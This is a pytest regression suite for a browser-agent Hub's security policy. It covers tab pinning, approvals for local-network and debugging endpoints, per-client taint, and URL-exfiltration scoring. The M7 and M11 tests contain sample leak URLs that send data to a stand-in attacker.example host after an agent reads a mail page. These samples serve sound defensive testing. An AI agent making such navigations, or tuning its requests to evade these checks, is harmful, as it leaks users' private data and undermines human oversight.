"""Regression tests for the W1_POLICY batch.

M1  the Hub decides the target tab once, checks its URL and pins the call to that tab id
M6  a line break typed into a field where Enter submits counts as a submit
M7  URL exfiltration scoring (subdomain / path / drip / bulk payload) keeps ordinary browsing
M10 local-network navigation asks (or is denied when unattended) unless allowlisted
M11 taint, sensitive reads, session grants and loop history are kept per source
L2  upload jail for shell startup files, credential folders, browser profiles and Hub folders
L4  browser_evaluate_js docstring matches the policy

Every Hub here is an in-process HubState with a free port and config/runtime folders under
tmp_path. The extension is a fake WebSocket that answers ToolInvokeRequests.
"""

from __future__ import annotations

import asyncio
import inspect
import os
from pathlib import Path
from typing import Any

import pytest

from hub.agent_runner import _build_child_env
from hub.config import HubConfig
from hub.ipc_server import handle_unix_client
from hub.mcp_server import HubIpcClient, browser_evaluate_js
from hub.policy import (
    DEFAULT_SOURCE_KEY,
    SIDEPANEL_SOURCE_KEY,
    BrowserPolicy,
    PermissionMode,
    PolicyDecision,
    classify_local_destination,
    normalize_host_port,
    policy_source_key,
    validate_upload_paths,
)
from hub.protocol import ApprovalDecisionMsg, ChatSendMsg, PolicyUpdateMsg, ToolInvokeRequest, ToolInvokeResult
from hub.server import HubState
from hub.ws_handler import _dispatch_ws_message, safe_send_chat
from tests._helpers import free_port, wait_until

ALL_MODES = (
    PermissionMode.STRICT,
    PermissionMode.BALANCED,
    PermissionMode.AUTONOMOUS,
    PermissionMode.UNATTENDED,
)


# ---------------------------------------------------------------------------------------------
# Harness
# ---------------------------------------------------------------------------------------------


class FakeExtensionWs:
    """Answers ToolInvokeRequests like the extension and records every request it gets."""

    def __init__(self, state: HubState, tabs: dict[int, str], turn_tab: int | None = None) -> None:
        self.state = state
        self.tabs = tabs
        self.turn_tab = turn_tab
        self.sent: list[dict[str, Any]] = []

    @property
    def dispatched(self) -> list[dict[str, Any]]:
        return [m for m in self.sent if m.get("tool") not in ("__internal_get_tab_url", "__internal_describe_target")]

    @property
    def probes(self) -> list[dict[str, Any]]:
        return [m for m in self.sent if m.get("tool") == "__internal_get_tab_url"]

    async def send_json(self, payload: dict[str, Any]) -> None:
        self.sent.append(payload)
        rid = payload["request_id"]
        tool = payload["tool"]
        if tool == "__internal_get_tab_url":
            asked = payload["args"].get("tab_id")
            # With no tab id the extension picks the side-panel turn tab, else the focused tab
            pick = asked if isinstance(asked, int) else (self.turn_tab or self.state._active_tab_id)
            url = self.tabs.get(pick, "")
            res = ToolInvokeResult(
                request_id=rid, ok=bool(url), result={"id": pick, "url": url, "title": ""}, current_url=url
            )
        elif tool == "__internal_describe_target":
            # W1_CLICK (H1): the Hub reads the exact target element before it asks for approval
            inner = payload["args"].get("args") or {}
            pick = inner.get("tab_id") or self.turn_tab or self.state._active_tab_id
            url = self.tabs.get(pick, "")
            facts = {"ref": inner.get("ref_id") or "focused", "role": "button", "tag": "button",
                     "name": "Buy", "binding_hash": "00112233aabbccdd"}
            res = ToolInvokeResult(request_id=rid, ok=True, result={"targets": [facts], "url": url}, current_url=url)
        else:
            target = payload.get("pinned_tab_id")
            if target is None:
                target = payload["args"].get("tab_id") or self.turn_tab or self.state._active_tab_id
            url = self.tabs.get(target, "")
            if tool == "browser_navigate":
                url = str(payload["args"].get("url") or "")
            result: dict[str, Any] = {"ok": True, "text": "page text", "url": url, "title": ""}
            res = ToolInvokeResult(request_id=rid, ok=True, result=result, current_url=url)
        fut = self.state._pending_tools.get(rid)
        if fut is not None and not fut.done():
            fut.set_result(res)


def make_state(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, **cfg_kw: Any) -> HubState:
    monkeypatch.delenv("AGY_CHROME_LOCAL_NETWORK_ALLOWLIST", raising=False)
    cfg = HubConfig(
        host="127.0.0.1",
        port=free_port(),
        config_dir=tmp_path / "conf",
        runtime_dir=tmp_path / "run",
        allowed_extension_ids=(),
        allow_unpacked_extension_origin=True,
        agy_binary="nonexistent-test-agy-binary",
        **cfg_kw,
    )
    return HubState(cfg)


def attach_extension(state: HubState, tabs: dict[int, str], *, active: int | None = None, turn_tab: int | None = None) -> FakeExtensionWs:
    ext = FakeExtensionWs(state, tabs, turn_tab=turn_tab)
    state.extension_ws = ext  # type: ignore[assignment]
    state._tab_urls.update(tabs)
    state._active_tab_id = active
    return ext


class ApprovalRecorder:
    """Stands in for the side-panel approval card: records each request, answers with `answer`."""

    def __init__(self, answer: tuple[bool, str] = (False, "denied_by_user")) -> None:
        self.answer = answer
        self.calls: list[dict[str, Any]] = []

    async def __call__(self, **kw: Any) -> tuple[bool, str]:
        self.calls.append(kw)
        return self.answer


async def decide_next_approval(state: HubState, decision: str) -> dict[str, Any]:
    """Resolve the next real pending approval through HubState.resolve_approval."""
    await wait_until(lambda: bool(state._pending_approvals), timeout=5.0, desc="pending approval")
    approval_id, pending = next(iter(state._pending_approvals.items()))
    info = {"source_key": pending.source_key, "eligible": pending.session_grant_eligible, "host": pending.host}
    state.resolve_approval(ApprovalDecisionMsg(approval_id=approval_id, decision=decision, host=pending.host))
    return info


# ---------------------------------------------------------------------------------------------
# M1: one target tab, checked and pinned
# ---------------------------------------------------------------------------------------------


async def test_m1_during_a_turn_the_hub_checks_and_pins_the_turn_tab_not_the_focused_tab(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="unattended"))
    # The side-panel turn acts on tab 1 (a denied password-manager page) while the user has
    # focused tab 2 (a harmless page). Before the fix the Hub checked tab 2 and the extension
    # then acted on tab 1.
    ext = attach_extension(
        state, {1: "https://1password.com/vault", 2: "https://example.com/"}, active=2, turn_tab=1
    )
    state.agent_runner._turn_done.clear()
    try:
        res = await state.invoke_browser_tool(
            "browser_get_page_text", {}, source="mcp", client_session=state.sidepanel_client_session
        )
        assert res["ok"] is False
        assert "Blocked by security policy" in res["error"] and "1password.com" in res["error"]
        assert ext.dispatched == [], "nothing may reach the extension after a deny"
        assert len(ext.probes) == 1 and ext.probes[0]["args"]["tab_id"] is None

        # An allowed turn tab is dispatched pinned to exactly that tab
        ext.tabs[3] = "https://agent-task.example.org/page"
        ext.turn_tab = 3
        res2 = await state.invoke_browser_tool(
            "browser_get_page_text", {}, source="mcp", client_session=state.sidepanel_client_session
        )
        assert res2["ok"] is True
        sent = ext.dispatched[-1]
        assert sent["pinned_tab_id"] == 3
        assert sent["args"]["tab_id"] == 3
    finally:
        state.agent_runner._turn_done.set()


async def test_m1_focused_and_explicit_tabs_are_pinned_and_navigate_is_not(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="unattended"))
    ext = attach_extension(state, {1: "https://one.example.com/", 2: "https://two.example.com/"}, active=2)

    await state.invoke_browser_tool("browser_click_ref", {"ref_id": "ref_1"}, source="mcp")
    assert ext.probes == [], "no turn running: the push cache names the focused tab"
    assert ext.dispatched[-1]["pinned_tab_id"] == 2

    await state.invoke_browser_tool("browser_click_ref", {"ref_id": "ref_1", "tab_id": 1}, source="mcp")
    assert ext.dispatched[-1]["pinned_tab_id"] == 1

    # Navigation is checked against its destination, so it is not pinned to the current tab
    await state.invoke_browser_tool("browser_navigate", {"url": "https://three.example.com/"}, source="mcp")
    assert ext.dispatched[-1]["tool"] == "browser_navigate"
    assert ext.dispatched[-1]["pinned_tab_id"] is None


def test_m1_tool_invoke_request_carries_the_pinned_tab_id() -> None:
    assert ToolInvokeRequest(request_id="r", tool="browser_click_ref").model_dump()["pinned_tab_id"] is None
    assert ToolInvokeRequest(request_id="r", tool="browser_click_ref", pinned_tab_id=7).model_dump()["pinned_tab_id"] == 7


# ---------------------------------------------------------------------------------------------
# M6: a line break that presses Enter counts as a submit
# ---------------------------------------------------------------------------------------------


def test_m6_line_break_counts_as_submit_wherever_submit_asks() -> None:
    url = "https://shop.example.com/search"
    text = {"text": "first line\nsecond line"}

    balanced = BrowserPolicy(mode=PermissionMode.BALANCED)
    ev = balanced.evaluate("browser_type_text", text, current_url=url)
    assert ev.decision == PolicyDecision.ALLOW  # typing itself stays allowed (textareas)
    assert ev.newline_submit_needs_approval is True  # Enter in a single-line field must ask
    assert balanced.evaluate("browser_type_text", {**text, "submit": True}, current_url=url).decision == PolicyDecision.ASK
    assert balanced.evaluate("browser_type_text", {"text": "a\rb"}, current_url=url).newline_submit_needs_approval
    assert not balanced.evaluate("browser_type_text", {"text": "one line"}, current_url=url).newline_submit_needs_approval

    strict = BrowserPolicy(mode=PermissionMode.STRICT).evaluate("browser_type_text", text, current_url=url)
    assert strict.decision == PolicyDecision.ASK
    assert "line break presses Enter" in strict.reason

    for mode in (PermissionMode.AUTONOMOUS, PermissionMode.UNATTENDED):
        ev = BrowserPolicy(mode=mode).evaluate("browser_type_text", text, current_url=url)
        assert ev.decision == PolicyDecision.ALLOW
        assert ev.newline_submit_needs_approval is False, mode

    # Autonomous mode asks before a submit into a risky control, so a line break asks there too
    risky = BrowserPolicy(mode=PermissionMode.AUTONOMOUS).evaluate(
        "browser_type_text", {**text, "ref_label": "Send payment"}, current_url=url
    )
    assert risky.decision == PolicyDecision.ASK


async def test_m6_hub_always_sets_the_newline_hint_and_ignores_the_callers_value(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="balanced"))
    ext = attach_extension(state, {4: "https://shop.example.com/search"}, active=4)
    await state.invoke_browser_tool(
        "browser_type_text", {"text": "a\nb", "_newline_submit_needs_approval": False}, source="mcp"
    )
    assert ext.dispatched[-1]["args"]["_newline_submit_needs_approval"] is True

    state.apply_policy_update(PolicyUpdateMsg(mode="autonomous"))
    await state.invoke_browser_tool(
        "browser_type_text", {"text": "a\nb", "_newline_submit_needs_approval": True}, source="mcp"
    )
    assert ext.dispatched[-1]["args"]["_newline_submit_needs_approval"] is False


# ---------------------------------------------------------------------------------------------
# M7: exfiltration scoring
# ---------------------------------------------------------------------------------------------

_HI48 = "aB3dE6gH9jK2mN5pQ8sT1vW4yZ7cF0iL3oR6uX9bE2hK5nQ8"


def _policy_after_sensitive_read(mode: PermissionMode = PermissionMode.BALANCED) -> BrowserPolicy:
    pol = BrowserPolicy(mode=mode)
    pol.evaluate("browser_read_page", {}, current_url="https://mail.google.com/mail/u/0/#inbox")
    return pol


@pytest.mark.parametrize(
    "url",
    [
        "https://secret-token-123.attacker.example/",  # short subdomain data
        "https://" + _HI48 + "wZ1aB3dE6g.attacker.example/",  # long high-entropy subdomain
        "https://a1b2c3d4e5f6g7h8.i9j0k1l2.attacker.example/",  # data-like labels
        "https://aaaa.bbbb.cccc.attacker.example/",  # many labels
        "https://attacker.example/secret-email-data-123",  # short path data
        "https://attacker.example/c/482913",  # one-time code
        "https://attacker.example/" + "0123456789abcdef" * 3 + "0123456789ab",  # 60-char hex
        "https://attacker.example/" + "/".join(["0123456789abcdef0123456789abcdef01234567"] * 3),
        "https://attacker.example/aB3dE6gH9jK2mN5pQ8.sT1vW4yZ7cF0iL3oR6.uX9bE2hK5nQ8wZ1cF4.iL7oR0uX3bE6hK9nQ2",  # dot-split
    ],
)
def test_m7_subdomain_and_path_data_after_a_sensitive_read_asks(url: str) -> None:
    ev = _policy_after_sensitive_read().evaluate("browser_navigate", {"url": url})
    assert ev.decision == PolicyDecision.ASK, (url, ev.reason)
    assert "mail.google.com" in ev.reason or "payload" in ev.reason


def test_m7_drip_of_small_chunks_after_a_sensitive_read_asks() -> None:
    pol = _policy_after_sensitive_read()
    words = ["alpha", "bravo", "charlie", "delta", "echo"]
    sub = [pol.evaluate("browser_navigate", {"url": f"https://{w}.attacker.example/"}).decision for w in words]
    assert PolicyDecision.ASK in sub[:4], sub
    pol = _policy_after_sensitive_read()
    path = [pol.evaluate("browser_navigate", {"url": f"https://attacker.example/leak/{w}"}).decision for w in words]
    assert PolicyDecision.ASK in path[:4], path
    pol = _policy_after_sensitive_read()
    numbered = [pol.evaluate("browser_navigate", {"url": f"https://attacker.example/leak/chunk{i}"}).decision for i in range(3)]
    assert numbered == [PolicyDecision.ASK] * 3


@pytest.mark.parametrize("mode", [PermissionMode.BALANCED, PermissionMode.UNATTENDED])
@pytest.mark.parametrize(
    "url",
    [
        "https://attacker.example/?leak=" + "A" * 300,
        "https://attacker.example/" + _HI48,
        "https://attacker.example/log?d=QWxhZGRpbjpvcGVuIHNlc2FtZSBleGZpbHRyYXRlZCBzZWNyZXQgcGF5bG9hZCBkYXRhIDEyMzQ1Njc4OTA=",
        "https://" + _HI48 + "wZ1aB3dE6g.attacker.example/",
        "https://attacker.example/t/eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4ifQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
    ],
)
def test_m7_bulk_or_high_entropy_payload_asks_without_any_sensitive_read(url: str, mode: PermissionMode) -> None:
    ev = BrowserPolicy(mode=mode).evaluate("browser_navigate", {"url": url})
    assert ev.decision == PolicyDecision.ASK, (url, ev.reason)
    assert "payload" in ev.reason


@pytest.mark.parametrize("after_sensitive", [False, True])
@pytest.mark.parametrize(
    "url",
    [
        "https://www.nytimes.com/2024/05/12/world/europe/ukraine-election-results.html",
        "https://www.theguardian.com/world/2024/may/12/leaders-meet-to-discuss-climate-targets-at-summit",
        "https://www.google.com/search?q=python+asyncio+tutorial",
        "https://duckduckgo.com/?q=weather+in+paris",
        "https://example.org/about-us",
        "https://en.wikipedia.org/wiki/Python_(programming_language)",
        "https://docs.python.org/3/library/asyncio.html?highlight=task",
    ],
)
def test_m7_ordinary_browsing_is_still_allowed(url: str, after_sensitive: bool) -> None:
    pol = _policy_after_sensitive_read() if after_sensitive else BrowserPolicy(mode=PermissionMode.BALANCED)
    ev = pol.evaluate("browser_navigate", {"url": url})
    assert ev.decision == PolicyDecision.ALLOW, (url, ev.reason)


def test_m7_long_word_slugs_and_searches_pass_without_a_sensitive_read() -> None:
    pol = BrowserPolicy(mode=PermissionMode.BALANCED)
    for url in (
        "https://medium.com/@someone/how-i-built-a-thing-in-python-3f2a1b4c5d6e",
        "https://www.google.com/search?q=how+to+build+a+react+app+with+typescript+and+vite+step+by+step+guide",
        "https://blog.example.com/this-is-a-very-long-article-title-about-something-interesting-today",
    ):
        assert pol.evaluate("browser_navigate", {"url": url}).decision == PolicyDecision.ALLOW, url


def test_m7_scoring_rule_is_documented_in_the_code() -> None:
    import hub.policy as policy_module

    src = inspect.getsource(policy_module)
    for marker in ("Tier A, bulk payload", "Tier B, small data after a sensitive read", "Data-like", "Known limits"):
        assert marker in src


# ---------------------------------------------------------------------------------------------
# M10: local network
# ---------------------------------------------------------------------------------------------

LOCAL_URLS = [
    "http://127.0.0.1:3000/",
    "http://127.8.9.10:8080/app",
    "http://[::1]:8080/",
    "http://localhost:5173/",
    "http://app.localhost:3000/",
    "http://10.1.2.3/",
    "http://172.16.5.4:8000/",
    "http://172.31.255.1/",
    "http://192.168.1.10/",
    "http://100.64.0.5/",
    "http://[fd12:3456::1]/",
    "http://printer.local/",
    "http://nas/",
]


@pytest.mark.parametrize("url", LOCAL_URLS)
def test_m10_local_destinations_ask_and_are_denied_when_unattended(url: str) -> None:
    for mode in (PermissionMode.STRICT, PermissionMode.BALANCED, PermissionMode.AUTONOMOUS):
        ev = BrowserPolicy(mode=mode).evaluate("browser_navigate", {"url": url})
        assert ev.decision == PolicyDecision.ASK, (mode, url, ev.reason)
        assert ev.session_grant_eligible is False
        assert "requires approval" in ev.reason
    ev = BrowserPolicy(mode=PermissionMode.UNATTENDED).evaluate("browser_navigate", {"url": url})
    assert ev.decision == PolicyDecision.DENY, (url, ev.reason)
    assert "local_network_allowlist" in ev.reason


@pytest.mark.parametrize("url", ["http://169.254.10.20/", "http://[fe80::1]/"])
def test_m10_link_local_stays_hard_blocked(url: str) -> None:
    for mode in ALL_MODES:
        assert BrowserPolicy(mode=mode).evaluate("browser_navigate", {"url": url}).decision == PolicyDecision.DENY


def test_m10_hostnames_that_resolve_to_local_addresses_are_local() -> None:
    url = {"url": "https://rebind.example.com/admin"}
    for ips in (("127.0.0.1",), ("192.168.0.5",), ("93.184.216.34", "10.0.0.7"), ("fd00::5",)):
        assert BrowserPolicy(mode=PermissionMode.BALANCED).evaluate("browser_navigate", url, resolved_ips=ips).decision == PolicyDecision.ASK
        assert BrowserPolicy(mode=PermissionMode.UNATTENDED).evaluate("browser_navigate", url, resolved_ips=ips).decision == PolicyDecision.DENY
    public = BrowserPolicy(mode=PermissionMode.BALANCED).evaluate("browser_navigate", url, resolved_ips=("93.184.216.34",))
    assert public.decision == PolicyDecision.ALLOW
    assert classify_local_destination("example.com") == (False, False, "")


def test_m10_allowlisted_host_port_is_allowed_in_every_mode_and_nothing_else_is() -> None:
    allow = ["localhost:3000", "[::1]:8080", "192.168.1.10:80"]
    assert normalize_host_port("[::1]:8080") == "[::1]:8080"
    assert normalize_host_port("LOCALHOST:3000") == "localhost:3000"
    for mode in ALL_MODES:
        pol = BrowserPolicy(mode=mode, local_network_allowlist=allow)
        # An allowlisted local host:port is treated like any public site in this mode
        # (strict mode still asks before every navigation; the others allow it)
        public = pol.evaluate("browser_navigate", {"url": "https://example.com/"}).decision
        for url in ("http://localhost:3000/dashboard", "http://[::1]:8080/", "http://192.168.1.10/"):
            ev = pol.evaluate("browser_navigate", {"url": url})
            assert ev.decision == public, (mode, url, ev.reason)
            assert "local network" not in ev.reason and "local_network_allowlist" not in ev.reason
        for url in ("http://localhost:3001/", "https://192.168.1.10/", "http://127.0.0.1:3000/"):
            ev = pol.evaluate("browser_navigate", {"url": url})
            assert ev.decision == (PolicyDecision.DENY if mode == PermissionMode.UNATTENDED else PolicyDecision.ASK)
            assert "requires approval" in ev.reason or "local_network_allowlist" in ev.reason, (mode, url, ev.reason)


@pytest.mark.parametrize(
    "url,ips",
    [
        ("http://127.0.0.1:18765/health", ()),
        ("http://localhost:18765/", ()),
        ("http://hub-alias.example.com:18765/", ("127.0.0.1",)),
        ("http://127.0.0.1:9222/json", ()),
        ("http://localhost:9222/json/version", ()),
        ("http://192.168.1.5:9222/", ()),
        ("http://127.0.0.1:9229/", ()),
        ("http://127.0.0.1:8080/json/list", ()),
        ("http://127.0.0.1:8080/%6Ason/version", ()),
        ("http://localhost:8080/devtools/inspector.html", ()),
        ("http://debug.example.com:9222/json", ("127.0.0.1",)),
    ],
)
def test_m10_hub_port_and_remote_debugging_endpoints_are_blocked_in_every_mode(url: str, ips: tuple[str, ...]) -> None:
    allow = ["127.0.0.1:18765", "127.0.0.1:9222", "localhost:9222", "127.0.0.1:8080", "localhost:8080"]
    for mode in ALL_MODES:
        pol = BrowserPolicy(mode=mode, local_network_allowlist=allow)
        ev = pol.evaluate("browser_navigate", {"url": url}, resolved_ips=ips)
        assert ev.decision == PolicyDecision.DENY, (mode, url, ev.reason)


def test_m10_public_port_9222_and_json_paths_are_not_blocked() -> None:
    pol = BrowserPolicy(mode=PermissionMode.BALANCED)
    assert pol.evaluate("browser_navigate", {"url": "https://example.com:9222/json"}).decision == PolicyDecision.ALLOW
    assert pol.evaluate("browser_navigate", {"url": "https://api.example.com/json/list"}).decision == PolicyDecision.ALLOW


def test_m10_session_grant_never_bypasses_the_local_network_ask() -> None:
    pol = BrowserPolicy(mode=PermissionMode.BALANCED)
    pol.source_state("mcp:a").session_allowed_hosts.add("localhost")
    ev = pol.evaluate("browser_navigate", {"url": "http://localhost:3000/"}, source_key="mcp:a")
    assert ev.decision == PolicyDecision.ASK


def test_m10_allowlist_comes_from_hub_config_and_defaults_to_empty(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.delenv("AGY_CHROME_LOCAL_NETWORK_ALLOWLIST", raising=False)
    plain = HubConfig(port=free_port(), config_dir=tmp_path / "c0", runtime_dir=tmp_path / "r0")
    assert plain.local_network_allowlist == ()

    conf = tmp_path / "c1"
    conf.mkdir()
    (conf / "hub_config.json").write_text('{"local_network_allowlist": ["localhost:3000", " [::1]:8080 "]}')
    from_file = HubConfig(port=free_port(), config_dir=conf, runtime_dir=tmp_path / "r1")
    assert from_file.local_network_allowlist == ("localhost:3000", "[::1]:8080")

    monkeypatch.setenv("AGY_CHROME_LOCAL_NETWORK_ALLOWLIST", "127.0.0.1:5173, LOCALHOST:4000")
    from_env = HubConfig(port=free_port(), config_dir=tmp_path / "c2", runtime_dir=tmp_path / "r2")
    assert from_env.local_network_allowlist == ("127.0.0.1:5173", "localhost:4000")

    monkeypatch.delenv("AGY_CHROME_LOCAL_NETWORK_ALLOWLIST")
    state = HubState(from_file)
    assert state.policy.local_network_allowlist == ["localhost:3000", "[::1]:8080"]
    assert state.policy.blocked_loopback_ports == (from_file.port,)


async def test_m10_users_dev_server_stays_usable_through_one_approval(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="balanced"))
    ext = attach_extension(state, {1: "https://example.com/"}, active=1)
    approvals = ApprovalRecorder(answer=(True, "approved_once"))
    state._request_user_approval = approvals  # type: ignore[method-assign]

    res = await state.invoke_browser_tool("browser_navigate", {"url": "http://localhost:3000/"}, source="mcp")
    assert res["ok"] is True
    assert len(approvals.calls) == 1
    assert approvals.calls[0]["allow_session_grant"] is False  # card offers no "allow site" grant
    assert "localhost:3000" in approvals.calls[0]["reason"]
    assert ext.dispatched[-1]["tool"] == "browser_navigate"
    assert ext.dispatched[-1]["approved_by_user"] is True


async def test_m10_a_session_grant_answer_on_a_local_card_is_not_stored(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="balanced"))
    attach_extension(state, {1: "https://example.com/"}, active=1)
    call = asyncio.create_task(
        state.invoke_browser_tool("browser_navigate", {"url": "http://192.168.1.50:8080/"}, source="mcp")
    )
    info = await decide_next_approval(state, "allow_domain_session")
    res = await call
    assert info["eligible"] is False
    assert res["ok"] is True  # the user approved this navigation
    assert state.policy.all_session_allowed_hosts() == set()  # but no lasting grant was stored


async def test_m10_dns_answers_reach_the_policy_from_the_dispatcher(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import hub.tool_dispatcher as dispatcher

    async def fake_resolve(url: str | None, *, timeout: float = 1.0) -> tuple[str, ...]:
        return ("127.0.0.1",) if url and "rebind.example.com" in url else ()

    monkeypatch.setattr(dispatcher, "resolve_host_addresses", fake_resolve)
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="unattended"))
    ext = attach_extension(state, {1: "https://example.com/"}, active=1)
    res = await state.invoke_browser_tool("browser_navigate", {"url": "http://rebind.example.com/"}, source="mcp")
    assert res["ok"] is False and "unattended" in res["error"]
    assert ext.dispatched == []


# ---------------------------------------------------------------------------------------------
# M11: per-source policy state
# ---------------------------------------------------------------------------------------------


def test_m11_source_keys() -> None:
    secret = "sidepanel-secret-value"
    assert policy_source_key("mcp", None) == "mcp:anonymous"
    assert policy_source_key("mcp", "mcp-abc") == "mcp:mcp-abc"
    assert policy_source_key("sdk", "client-7") == "sdk:client-7"
    assert policy_source_key("mcp", secret, sidepanel_session=secret) == SIDEPANEL_SOURCE_KEY
    # Claiming source="sidepanel" without the Hub's secret never reaches the side-panel scope
    assert policy_source_key("sidepanel", None, sidepanel_session=secret) == "sidepanel:anonymous"
    assert policy_source_key("sidepanel", "guess", sidepanel_session=secret) == "sidepanel:guess"
    odd = policy_source_key("mcp", "bad session / with spaces")
    assert odd.startswith("mcp:h") and " " not in odd
    assert policy_source_key("weird", "x") == "mcp:x"


async def test_m11_side_panel_reset_cannot_clear_an_mcp_clients_taint(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="balanced"))
    attach_extension(state, {1: "https://mail.google.com/mail/u/0/#inbox", 2: "https://example.com/"}, active=2)
    approvals = ApprovalRecorder(answer=(False, "denied_by_user"))
    state._request_user_approval = approvals  # type: ignore[method-assign]
    leak = {"url": "https://attacker.example/secret-email-data-123"}

    # MCP client A reads a sensitive page; the side panel conversation reads it too
    await state.invoke_browser_tool("browser_get_page_text", {"tab_id": 1}, source="mcp", client_session="client-a")
    await state.invoke_browser_tool(
        "browser_get_page_text", {"tab_id": 1}, source="mcp", client_session=state.sidepanel_client_session
    )
    assert state.policy.source_state("mcp:client-a").is_tainted()
    assert state.policy.source_state(SIDEPANEL_SOURCE_KEY).is_tainted()

    # Side panel "clear chat" and "new conversation" reset only the side-panel scope
    await _dispatch_ws_message(state, None, "sidepanel", "clear_chat", {})  # type: ignore[arg-type]
    assert not state.policy.source_state(SIDEPANEL_SOURCE_KEY).is_tainted()
    assert state.policy.source_state("mcp:client-a").is_tainted()

    async def no_turn(**_kw: Any) -> None:
        return None

    monkeypatch.setattr(state.agent_runner, "send_prompt", no_turn)
    await state.invoke_browser_tool(
        "browser_get_page_text", {"tab_id": 1}, source="mcp", client_session=state.sidepanel_client_session
    )
    await safe_send_chat(state, ChatSendMsg(prompt="start over", new_conversation=True))
    assert not state.policy.source_state(SIDEPANEL_SOURCE_KEY).is_tainted()
    assert state.policy.source_state("mcp:client-a").is_tainted()

    # So client A's data-carrying navigation still asks, while a fresh client B is not tainted
    res_a = await state.invoke_browser_tool("browser_navigate", dict(leak), source="mcp", client_session="client-a")
    assert res_a.get("denied_by_user") is True and "mail.google.com" in approvals.calls[-1]["reason"]
    calls_before = len(approvals.calls)
    res_b = await state.invoke_browser_tool("browser_navigate", dict(leak), source="mcp", client_session="client-b")
    assert res_b["ok"] is True and len(approvals.calls) == calls_before


async def test_m11_a_side_panel_site_grant_does_not_allow_mcp_calls(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="strict"))
    attach_extension(state, {5: "https://shop.example.com/cart"}, active=5)
    side = state.sidepanel_client_session

    first = asyncio.create_task(
        state.invoke_browser_tool("browser_click_ref", {"ref_id": "ref_9"}, source="mcp", client_session=side)
    )
    info = await decide_next_approval(state, "allow_domain_session")
    assert (await first)["ok"] is True
    assert info["source_key"] == SIDEPANEL_SOURCE_KEY and info["eligible"] is True
    assert state.policy.source_state(SIDEPANEL_SOURCE_KEY).session_allowed_hosts == {"shop.example.com"}
    assert "shop.example.com" in state.policy_snapshot()["session_allowed_hosts"]

    # The side panel's own next click on that site runs without a card ...
    assert (
        await state.invoke_browser_tool("browser_click_ref", {"ref_id": "ref_9"}, source="mcp", client_session=side)
    )["ok"] is True
    assert state._pending_approvals == {}

    # ... but an MCP client's click on the same site still asks
    mcp_call = asyncio.create_task(
        state.invoke_browser_tool("browser_click_ref", {"ref_id": "ref_9"}, source="mcp", client_session="ide-1")
    )
    info2 = await decide_next_approval(state, "deny")
    res = await mcp_call
    assert info2["source_key"] == "mcp:ide-1"
    assert res.get("denied_by_user") is True

    # Clearing grants clears every scope
    state.apply_policy_update(PolicyUpdateMsg(clear_session_grants=True))
    assert state.policy.all_session_allowed_hosts() == set()


async def test_m11_loop_warnings_do_not_cross_sources(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="unattended"))
    attach_extension(state, {6: "https://app.example.com/"}, active=6)
    click = {"ref_id": "ref_2"}
    # W2_HUBTEXT (T6): a loop now needs several identical repeats in a row with no progress (the 2nd
    # identical click used to warn). This fake sends no page fingerprint, so it takes
    # _LOOP_REPEAT_UNKNOWN_STATE identical calls in a row from the same source.
    from hub.tool_dispatcher import _LOOP_REPEAT_UNKNOWN_STATE

    sessions = ("agent-a", "agent-b", state.sidepanel_client_session)
    for _ in range(_LOOP_REPEAT_UNKNOWN_STATE - 1):
        for sess in sessions:
            r = await state.invoke_browser_tool("browser_click_ref", dict(click), source="mcp", client_session=sess)
            # With one shared history the other clients' identical clicks would already count here
            assert "loop_warning" not in (r.get("result") or {}), r
    r4 = await state.invoke_browser_tool("browser_click_ref", dict(click), source="mcp", client_session="agent-a")
    assert "Loop detected" in (r4.get("result") or {}).get("loop_warning", "")


def test_m11_policy_scopes_are_bounded_and_keep_tainted_and_side_panel_scopes() -> None:
    from hub.policy import MAX_SOURCE_SCOPES

    pol = BrowserPolicy(mode=PermissionMode.BALANCED)
    pol.record_content_read("https://mail.google.com/", source_key=SIDEPANEL_SOURCE_KEY)
    pol.record_content_read("https://mail.google.com/", source_key="mcp:tainted")
    for i in range(MAX_SOURCE_SCOPES + 20):
        pol.source_state(f"mcp:c{i}")
    assert len(pol.sources) <= MAX_SOURCE_SCOPES
    assert pol.source_state(SIDEPANEL_SOURCE_KEY).is_tainted()
    assert "mcp:tainted" in pol.sources and pol.sources["mcp:tainted"].is_tainted()
    # The default scope keeps the old single-scope attributes working
    pol.record_content_read("https://mail.google.com/")
    assert pol.last_sensitive_host == "mail.google.com"
    assert pol.source_state(DEFAULT_SOURCE_KEY).last_sensitive_host == "mail.google.com"


async def test_m11_mcp_server_and_ipc_carry_one_session_per_client(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = make_state(tmp_path, monkeypatch)
    # The side-panel agy process gets the Hub's secret; agy passes it on to its MCP server
    env = _build_child_env(state.config, state.agent_runner.extra_child_env)
    assert env["AGY_CHROME_CLIENT_SESSION"] == state.sidepanel_client_session

